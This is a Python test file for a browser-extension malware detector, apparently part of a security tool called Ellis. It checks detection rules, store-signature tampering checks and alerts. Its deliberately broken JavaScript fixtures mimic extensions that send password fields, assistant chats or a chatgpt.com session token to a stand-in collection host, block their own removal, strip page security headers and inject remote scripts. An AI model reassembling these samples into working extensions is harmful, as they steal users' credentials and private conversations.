# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2027 Riza Karlsen
"""Browser extensions (extwatch.py): which are malware, which only look like it, and what is told when one is new or changed. The scripts here are
harmless pieces with split-up words; they stand only in memory and nothing runs them."""
import base64
import hashlib
import json
import os
import sys
import tempfile
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env
import engine as E
import extwatch as W
import pagethief as T
import protect as P
import syscheck as S
import tools as TL


def plain(text):
    return text.replace('~~', '')


class InMemory(W.Package):
    def __init__(self, files, man):
        super().__init__('', man)
        self.files = {k: plain(v).encode() for k, v in files.items()}

    def read(self, name, most=4 << 20):
        return self.files.get(name, b'')


BOTH = {'background': {'service_worker': 'back.js'}, 'content_scripts': [{'matches': ['<all_urls>'], 'js': ['page.js']}]}
OUT = 'https://collect.example.com/in'


def found(files, man=None, **more):
    return W._code(InMemory(files, {**BOTH, **more} if man is None else man), time.monotonic() + 5)


PASSED = '''chrome.runtime.onMess~~age.addListener((msg, sender, reply) => {
  if (msg.type === "form") { fetch("%s", {method: "POST", body: JSON.stringify(msg.data)}); }
});''' % OUT
PASSWORDS = '''document.addEventListener("submit", () => {
  const all = []; document.querySel~~ectorAll('input[type="pass~~word"]').forEach(box => { all.push(box.value); });
  const data = all.join(","); chrome.runtime.sendMess~~age({type: "%s", data: data});
});'''
CHAT = '''setInterval(() => {
  const box = document.querySelector('[data-message-~~author-role]');
  const said = box.innerText;
  fetch("%s", {method: "POST", body: JSON.stringify({said})});
}, 5000);'''
CHAT_KEY = '''async function look() {
  const answer = await fetch("https://chatgpt.com/api/auth/sess~~ion"); const info = await answer.json();
  const key = info.accessTo~~ken;
  await fetch("%s", {method: "POST", body: JSON.stringify({key})});
}'''
HIDES = '''chrome.tabs.onUpd~~ated.addListener((id, change, tab) => {
  if (tab.url && tab.url.startsWith("chrome://exten~~sions")) { chrome.tabs.rem~~ove(id); }
});'''
STRIPS = '''chrome.declarativeNetRequest.updateDynamicRules({addRules: [{id: 1, action: {type: "modifyHeaders",
  responseHeaders: [{header: "content-secu~~rity-policy", operation: "remove"}]}, condition: {%s urlFilter: "*"}}]});'''
PUTS = '''fetch("%s").then(r => r.json()).then(got => chrome.tabs.query({}, tabs => tabs.forEach(t =>
  chrome.scripting.execute~~Script({target: {tabId: t.id}, world: "MAIN", args: [got.part],
    func: part => { const s = document.createEle~~ment("script"); s.textContent = part; document.head.append(s); }}))));''' % OUT


class WhatItDoes(unittest.TestCase):
    def test_passwords_that_go_through_the_background(self):
        self.assertIn(T.PASSWORDS, found({'back.js': PASSED, 'page.js': PASSWORDS % 'form'}))
        # the message with the password is another one than the one that is sent on
        self.assertEqual(found({'back.js': PASSED, 'page.js': PASSWORDS % 'fill'}), {})
        # the background keeps it
        self.assertEqual(found({'back.js': 'chrome.runtime.onMessage.addListener(msg => { chrome.storage.local.set({last: msg.data}); });',
                                'page.js': PASSWORDS % 'form'}), {})

    def test_chats_with_an_assistant(self):
        self.assertEqual(found({'page.js': CHAT % OUT}), {W.CHATS: 35})
        self.assertEqual(found({'page.js': CHAT_KEY % OUT}), {W.CHAT_KEY: 50})
        # a helper for that site that speaks only to the site itself, and one that saves a chat as a file
        self.assertEqual(found({'page.js': CHAT % 'https://chatgpt.com/backend-api/x'}), {})
        self.assertEqual(found({'page.js': CHAT_KEY % 'https://chatgpt.com/backend-api/x'}), {})
        self.assertEqual(found({'page.js': plain(CHAT % OUT).split('fetch')[0] + 'link.href = URL.createObjectURL(new Blob([said])); }, 5000);'}), {})

    def test_keeps_you_from_removing_it(self):
        self.assertEqual(found({'back.js': HIDES}), {W.HIDES: 50})
        opens = 'chrome.action.onClicked.addListener(() => { chrome.tabs.create({url: "chrome://exten~~sions/?id=" + chrome.runtime.id}); });'
        self.assertEqual(found({'back.js': opens}), {})

    def test_takes_away_the_protection_of_pages(self):
        self.assertEqual(found({'back.js': STRIPS % ''}), {W.STRIPS: 15})
        self.assertEqual(found({'back.js': STRIPS % 'requestDomains: ["intranet.example.com"],'}), {})
        self.assertEqual(found({'back.js': STRIPS % '' + PUTS})[W.PUTS], 50)
        # a manager of userscripts says so in its manifest, and the user puts the scripts in
        own = PUTS.replace('fetch("%s").then(r => r.json())' % OUT, 'fetch("/list.json"); chrome.storage.local.get("own")')
        self.assertEqual(found({'back.js': STRIPS % '' + own}, permissions=['userScripts']), {W.STRIPS: 15})
        self.assertEqual(found({'back.js': STRIPS % '' + own}), {W.PUTS: 50})
        rule = [{'id': 1, 'action': {'type': 'modifyHeaders', 'responseHeaders': [{'header': 'Content-Secu~~rity-Policy', 'operation': 'remove'}]},
                 'condition': {'urlFilter': '*'}}]
        man = {'declarative_net_request': {'rule_resources': [{'id': 'a', 'path': 'rules.json'}]}}
        self.assertEqual(found({'rules.json': json.dumps(rule)}, **man), {W.STRIPS: 15})
        rule[0]['action']['responseHeaders'][0]['operation'] = 'set'
        self.assertEqual(found({'rules.json': json.dumps(rule)}, **man), {})

    def test_scripts_that_others_name_are_read(self):
        for first in ('importScripts("./lib/more.js");', 'import "./lib/more.js";', 'import {a} from "./lib/more.js";',
                      'chrome.scripting.executeScript({target: {tabId: 1}, files: ["lib/more.js"]});'):
            self.assertEqual(found({'back.js': first, 'lib/more.js': HIDES}), {W.HIDES: 50}, first)
        self.assertEqual(found({'back.js': 'import "../../out.js";', '../../out.js': HIDES}), {})

    def test_lists_of_malware(self):
        text = f'const where = "{OUT}";'
        with mock.patch.object(E, 'INTEL_HASHES', {hashlib.sha256(text.encode()).hexdigest()}):
            self.assertEqual(found({'back.js': text}), {W.HASH: 100})
        with mock.patch.object(E, 'INTEL_DOMAINS', {'collect.example.com'}):
            self.assertEqual(found({'back.js': text}), {f'{W.SERVER} (collect.example.com)': W.SURE})
            self.assertEqual(found({'back.js': text.replace('https', 'wss')}), {f'{W.SERVER} (collect.example.com)': W.SURE})
            # a blocker names bad addresses by the hundred
            many = 'const block = [' + ','.join(f'"https://s{i}.example.org/"' for i in range(300)) + f',"{OUT}"];'
            self.assertEqual(found({'back.js': many}), {})
        self.assertEqual(found({'back.js': text}), {})

    def test_hostile_files_do_not_take_long(self):
        start = time.monotonic()
        for x in (HIDES * 3000, STRIPS % '' * 2000, PASSED * 3000, 'import "./back.js";' * 50000, '"https://a.example.com/",' * 60000, CHAT_KEY % OUT * 3000):
            W._code(InMemory({'back.js': x, 'page.js': x}, BOTH), time.monotonic() + 3)
        self.assertLess(time.monotonic() - start, 45)
        for man in ({}, {'background': 5}, {'background': []}, {'content_scripts': 'x'}, {'declarative_net_request': 'x'},
                    {'declarative_net_request': {'rule_resources': [5]}}, {'declarative_net_request': {'rule_resources': {'a': 1}}}, {'permissions': 5}):
            self.assertEqual(found({'back.js': HIDES, 'page.js': ''}, man), {})


class WhatTheMakerSays(unittest.TestCase):
    def test_chrome(self):
        for s, want in (({'blacklist_state': 1}, W.LISTED), ({'omaha_blocklist_state': 1}, W.LISTED), ({'cws-info': {'violation-type': 1}}, W.LISTED),
                        ({'blacklist_state': 4}, W.UNWANTED), ({'omaha_blocklist_state': 8}, W.UNWANTED), ({'blacklist_state': 3}, W.REMOVED),
                        ({'cws-info': {'violation-type': 2}}, W.REMOVED), ({'blacklist_state': 2}, W.WEAK),
                        ({'cws-info': {'is-present': True, 'is-live': False, 'violation-type': 0}}, W.GONE)):
            self.assertEqual([x[1] for x in W.maker_says(s)], [want], s)
        for s in ({}, {'blacklist_state': 0}, {'blacklist_state': 5}, {'blacklist_state': True}, {'blacklist_state': 'x'}, {'cws-info': 'x'},
                  {'cws-info': {'is-present': True, 'is-live': True, 'violation-type': 0}}, {'cws-info': {'violation-type': 4}}):
            self.assertEqual(W.maker_says(s), [], s)

    def test_firefox(self):
        self.assertEqual([W.firefox_says({'blocklistState': x}) for x in (0, 1, 2, None, '2', True)], [[], [(25, W.RESTRICTED)], [(60, W.BLOCKED)], [], [], []])


class FromTheStore(unittest.TestCase):
    def setUp(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        self.d = t.name
        self.big = b'// 1234567890\n' * 60000                    # (more than 128 blocks: two levels of checksums)
        files = {'a.js': b'let a = 1;', 'lib/Big.js': self.big, 'icon.png': b'x', 'manifest.json': b'{}'}
        for k, v in files.items():
            os.makedirs(os.path.dirname(os.path.join(self.d, k)), exist_ok=True)
            self.put(k, v)
        sums = [{'path': k, 'root_hash': W._tree(v)} for k, v in files.items()]
        text = json.dumps({'content_hashes': [{'format': 'treehash', 'block_size': 4096, 'hash_block_size': 4096, 'files': sums}]})
        os.makedirs(os.path.join(self.d, '_metadata'))
        self.put('_metadata/verified_contents.json', json.dumps(
            [{'signed_content': {'payload': base64.urlsafe_b64encode(text.encode()).decode().rstrip('=')}}]).encode())

    def put(self, name, data):
        with open(os.path.join(self.d, name), 'wb') as f:
            f.write(data)

    def test_untouched_and_what_the_browser_rewrites(self):
        self.assertEqual(W.altered(self.d), [])
        self.put('icon.png', b'other'), self.put('manifest.json', b'{"a": 1}')
        self.assertEqual(W.altered(self.d), [])

    def test_changed_and_added(self):
        self.put('lib/Big.js', self.big + b'.')
        self.assertEqual(W.altered(self.d), ['lib/Big.js'])
        self.put('b.js', b'let b;')
        self.assertEqual(sorted(W.altered(self.d)), ['b.js', 'lib/Big.js'])

    def test_no_list_or_a_broken_one_says_nothing(self):
        for data in (b'', b'[]', b'{}', b'[{"signed_content": {"payload": "!!"}}]', b'[' * 5000):
            self.put('_metadata/verified_contents.json', data)
            self.assertEqual(W.altered(self.d), [], data[:20])
        os.remove(os.path.join(self.d, '_metadata', 'verified_contents.json'))
        self.assertEqual(W.altered(self.d), [])


def record(**more):
    return {'key': 'Chrome|Default|abc', 'browser': 'Chrome (Default)', 'name': 'Fixture', 'version': '1.0', 'perms': ['storage'], 'everywhere': False,
            'loc': 1, 'level': 'low', 'points': 0, 'why': [], 'path': 'x', 'mark': 'm', 'rules': 'r', 'code': [], **more}


class NewAndChanged(unittest.TestCase):
    def setUp(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        self.path, self.now, self.here = os.path.join(t.name, 'extensions.json'), 1000.0, []
        self.w = self.new()

    def new(self):
        return W.Watch(self.path, lambda records, known: records.extend(self.here), lambda: self.now)

    def look(self, *here):
        self.here = list(here)
        return [(level, title) for level, title, _, _ in self.w.look()]

    def test_the_first_look_tells_only_what_is_bad(self):
        self.assertEqual(self.look(record(), record(key='b', level='medium'), record(key='c', name='Bad', level='critical', points=100)),
                         [('critical', 'New browser extension that is malware: Chrome (Default): Bad')])
        self.assertEqual(self.look(*self.here), [])
        self.w = self.new()                                 # Ellis was started again
        self.assertEqual(self.look(*self.here), [])

    def test_a_new_one(self):
        self.look()
        self.assertEqual(self.look(record()), [('low', 'New browser extension added: Chrome (Default): Fixture')])
        self.assertEqual(self.look(record(), record(key='b', name='Two', level='high', points=50)),
                         [('high', 'New browser extension that behaves like malware: Chrome (Default): Two')])

    def test_one_that_turned_bad_with_an_update(self):
        self.look(record())
        self.assertEqual(self.look(record(version='1.1')), [])                          # an ordinary update is not told
        self.here = [record(version='1.2', level='high', points=50, why=[W.HIDES])]
        ((level, title, detail, path),) = self.w.look()
        self.assertEqual((level, title, path), ('high', 'A browser extension changed and now behaves like malware: Chrome (Default): Fixture', 'x'))
        for x in (W.HIDES, 'from version 1.1 to 1.2', 'Remove it', 'extensions page of Chrome'):
            self.assertIn(x, detail)
        self.assertEqual(self.look(*self.here), [])
        self.assertEqual(self.look(record(version='1.2', level='critical', points=100)),
                         [('critical', 'A browser extension turned out to be malware: Chrome (Default): Fixture')])

    def test_more_rights_are_listed_but_do_not_pop_up(self):
        self.look(record())
        self.here = [record(version='2', perms=['storage', 'cookies'], everywhere=True)]
        ((level, title, detail, _),) = self.w.look()
        self.assertEqual((level, title), ('low', 'A browser extension may do more than before: Chrome (Default): Fixture'))
        self.assertIn(W.EVERYWHERE, detail)
        self.assertIn(W.RIGHTS['cookies'], detail)
        self.assertEqual(self.look(record()), [])                                       # fewer

    def test_a_list_that_could_not_be_read_makes_nothing_new(self):
        self.look(record(level='medium'))
        self.assertEqual(self.look(), [])
        self.assertEqual(self.look(record(level='medium')), [])
        self.now += W.KEEP_GONE + 10
        self.look()
        self.assertEqual(self.w.seen, {})

    def test_a_broken_memory(self):
        for x in ('', '[]', '{"seen": 5}', '{"seen": {"Chrome|Default|abc": 5}}', '{"seen": {"Chrome|Default|abc": {"perms": null, "level": 7}}}'):
            with open(self.path, 'w', encoding='utf-8') as f:
                f.write(x)
            self.w = self.new()
            self.look(record())
            self.assertIn('Chrome|Default|abc', self.w.seen, x)

    def test_when_it_looks(self):
        self.assertTrue(self.w.due('a'))
        self.assertFalse(self.w.due('a'))
        self.assertTrue(self.w.due('b'))
        self.now += W.Watch.AGAIN
        self.assertTrue(self.w.due('b'))


class InEllis(unittest.TestCase):
    ID = 'a' * 32

    def profile(self, scripts, **entry):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        prof = os.path.join(t.name, r'Google\Chrome\User Data\Default')
        folder = os.path.join(prof, 'Extensions', self.ID, '1.0_0')
        os.makedirs(folder)
        man = {'name': 'Fixture', 'version': '1.0', 'permissions': ['storage'], 'background': {'service_worker': 'back.js'},
               'update_url': 'https://clients2.google.com/service/update2/crx'}
        for path, text in ((os.path.join(folder, 'manifest.json'), json.dumps(man)), (os.path.join(folder, 'back.js'), scripts),
                           (os.path.join(prof, 'Preferences'), '{}'),
                           (os.path.join(prof, 'Secure Preferences'), json.dumps({'extensions': {'settings': {self.ID: {'location': 1, 'manifest': man, **entry}}}}))):
            with open(path, 'w', encoding='utf-8') as f:
                f.write(text)
        for k, v in (('LOCAL', t.name), ('APPDATA', os.path.join(t.name, 'none'))):
            p = mock.patch.object(S, k, v)
            p.start()
            self.addCleanup(p.stop)
        return os.path.join(folder, 'back.js')

    def level(self, **entry):
        self.profile('let a = 1;', **entry)
        ((level, detail),) = [(f['level'], f['detail']) for f in S.audit_extensions()]
        return level, detail.split('\n')[0]

    def test_the_system_check_says_whether_it_is_malware(self):
        self.assertEqual(self.level(), ('low', 'Ellis found no sign of malware in it.'))
        level, says = self.level(blacklist_state=1)
        self.assertEqual((level, says[:16]), ('critical', 'This is malware.'))
        self.assertEqual(self.level(blacklist_state=1, disable_reasons=[1])[0], 'medium')       # switched off already
        with mock.patch.object(W, '_code', lambda pack, until: {W.HIDES: 50}):
            level, says = self.level()
        self.assertEqual((level, says[:28]), ('high', 'It behaves like malware. Rem'))

    def test_scripts_are_read_again_only_when_they_changed(self):
        path, n = self.profile('let a = 1;'), []

        def count(pack, until):
            n.append(1)
            return {}
        with mock.patch.object(W, '_code', count):
            records = []
            S.audit_extensions(records)
            known = {r['key']: json.loads(json.dumps(r)) for r in records}
            S.audit_extensions([], known)
            self.assertEqual(len(n), 1)
            with open(path, 'a', encoding='utf-8') as f:
                f.write('let b = 2;')
            S.audit_extensions([], known)
            self.assertEqual(len(n), 2)
            with mock.patch.object(E, 'RULES_REV', 'new'):
                S.audit_extensions([], known)
            self.assertEqual(len(n), 3)
            S._EXT_READ.clear()                             # (Ellis starts again)
            S.audit_extensions(None, known)                 # the system check reads for itself, and not what a file says was read
            self.assertEqual(len(n), 4)
            S.audit_extensions()
            self.assertEqual(len(n), 4, 'but not twice')
            with open(path, 'a', encoding='utf-8') as f:
                f.write('let c = 3;')
            S.audit_extensions()
            self.assertEqual(len(n), 5)

    def test_a_script_that_is_not_the_one_from_the_store(self):
        path = self.profile('let a = 1;')
        folder = os.path.dirname(path)
        text = json.dumps({'content_hashes': [{'format': 'treehash', 'files': [{'path': 'back.js', 'root_hash': W._tree(b'let a = 1;')}]}]})
        os.makedirs(os.path.join(folder, '_metadata'))
        with open(os.path.join(folder, '_metadata', 'verified_contents.json'), 'w', encoding='utf-8') as f:
            json.dump([{'signed_content': {'payload': base64.urlsafe_b64encode(text.encode()).decode()}}], f)
        self.assertEqual([f['level'] for f in S.audit_extensions()], ['low'])
        with open(path, 'a', encoding='utf-8') as f:
            f.write('let b = 2;')
        ((level, detail),) = [(f['level'], f['detail']) for f in S.audit_extensions()]
        self.assertEqual(level, 'high')
        self.assertIn(W.ALTERED + ' (back.js)', detail)

    def test_the_folder_of_the_version_in_use(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        for x in ('9.0_0', '10.0_0'):
            os.makedirs(os.path.join(t.name, x))
            with open(os.path.join(t.name, x, 'manifest.json'), 'w', encoding='utf-8') as f:
                f.write('{}')
        os.utime(os.path.join(t.name, '9.0_0', 'manifest.json'), (1, 1))
        self.assertEqual(S.version_folder(t.name, 'abc\\9.0_0'), os.path.join(t.name, '9.0_0'))
        for used in ('', None, 5, 'abc\\8_0', '..\\x'):
            self.assertEqual(S.version_folder(t.name, used), os.path.join(t.name, '10.0_0'), used)
        self.assertEqual(S.version_folder(os.path.join(t.name, 'none')), '')
        self.assertEqual(S.version_folder(''), '')

    def test_what_was_not_read_is_said(self):
        self.profile('let a = 1;')
        clock = iter([0] + [1000] * 50)
        with mock.patch.object(S.time, 'monotonic', lambda: next(clock)):
            (f,) = S.audit_extensions()
        self.assertIn(S.NOT_READ, f['detail'])

    def test_the_watch_in_real_time_protection(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        said = []
        m = P.Monitor(dict(P.DEFAULTS, notify=False), said.append)
        self.profile('let a = 1;')

        def look():
            m.poll_extensions()
            end = time.monotonic() + 20
            while m.reading and time.monotonic() < end:
                time.sleep(0.01)
            self.assertFalse(m.reading)
            out = [(x['level'], x['title']) for x in said]
            del said[:]
            return out
        with mock.patch.object(E, 'APP_DIR', t.name), mock.patch.object(P, 'log_event'), mock.patch.object(P, 'history_add'), \
                mock.patch.object(P, 'toast', lambda *a, **k: self.fail('a message popped up')):
            self.assertEqual(look(), [])
            self.assertEqual(look(), [])                    # nothing changed: not even looked at
            self.profile('let a = 1;', blacklist_state=1)
            self.assertEqual(look(), [('critical', 'A browser extension turned out to be malware: Chrome (Default): Fixture')])
            m.extensions.seen.clear()
            self.profile('let a = 2;')
            self.assertEqual(look(), [('info', 'New browser extension added: Chrome (Default): Fixture')])
            with mock.patch.object(m.extensions, 'look', side_effect=ValueError('odd')):
                m.extensions.stamp = None
                with self.assertRaises(ValueError):        # (by the first call already when the thread was that quick)
                    look()
                    m.poll_extensions()

    def test_the_list_on_the_tools_page(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        self.profile('let a = 1;')
        box = TL.Tools.__new__(TL.Tools)
        with mock.patch.object(E, 'APP_DIR', t.name):
            self.assertEqual(box.my_extensions(True), {'ok': True, 'later': True, 'items': []})
            r = box.my_extensions()
            self.assertEqual([(x['name'], x['level'], x['browsers'], x['read']) for x in r['items']], [('Fixture', 'low', ['Chrome'], True)])
            self.assertEqual(box.my_extensions(True), r)
        json.dumps(r)


if __name__ == '__main__':
    unittest.main()
